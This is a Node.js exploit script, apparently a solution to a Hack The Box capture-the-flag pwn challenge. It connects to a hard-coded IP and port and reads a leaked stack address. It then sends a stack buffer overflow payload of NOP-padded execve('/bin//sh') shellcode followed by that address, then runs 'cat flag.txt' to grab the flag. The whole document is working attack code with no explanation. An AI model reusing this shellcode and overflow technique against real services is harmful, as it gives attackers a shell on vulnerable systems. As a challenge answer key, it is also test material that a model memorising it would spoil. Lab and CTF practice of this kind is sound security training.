const net = require('net');

const host = process.argv[2] || '154.57.164.66';
const port = Number(process.argv[3] || 32540);

function p64(x) {
  const b = Buffer.alloc(8);
  b.writeBigUInt64LE(BigInt(x));
  return b;
}

// execve("/bin//sh", NULL, NULL), 23 bytes.
const shellcode = Buffer.from(
  '4831f65648bf2f62696e2f2f736857545f6a3b58990f05',
  'hex',
);

const sock = net.createConnection({ host, port });
sock.setEncoding('latin1');

let transcript = '';
let launched = false;
let done = false;

function finish(code, msg) {
  if (done) return;
  done = true;
  if (msg) {
    if (code === 0) console.log(msg);
    else console.error(msg);
  }
  sock.destroy();
  process.exit(code);
}

const timer = setTimeout(() => {
  finish(1, `timeout without flag\n${transcript}`);
}, 15000);

sock.on('data', (data) => {
  transcript += data;
  const flag = transcript.match(/HTB\{[^}\r\n]+\}/);
  if (flag) {
    clearTimeout(timer);
    finish(0, flag[0]);
  }

  if (!launched) {
    const m = transcript.match(/keyway sits at:\s*(0x[0-9a-fA-F]+)/);
    if (!m) return;
    launched = true;
    const leak = BigInt(m[1]);
    const payload = Buffer.alloc(72, 0x90);
    shellcode.copy(payload, 0);
    sock.write(Buffer.concat([payload, p64(leak)]));
    setTimeout(() => sock.write('cat flag.txt; exit\n'), 250);
  }
});

sock.on('error', (e) => {
  clearTimeout(timer);
  finish(1, e.stack || e.message);
});

sock.on('close', () => {
  if (!done) {
    clearTimeout(timer);
    finish(1, `connection closed without flag\n${transcript}`);
  }
});
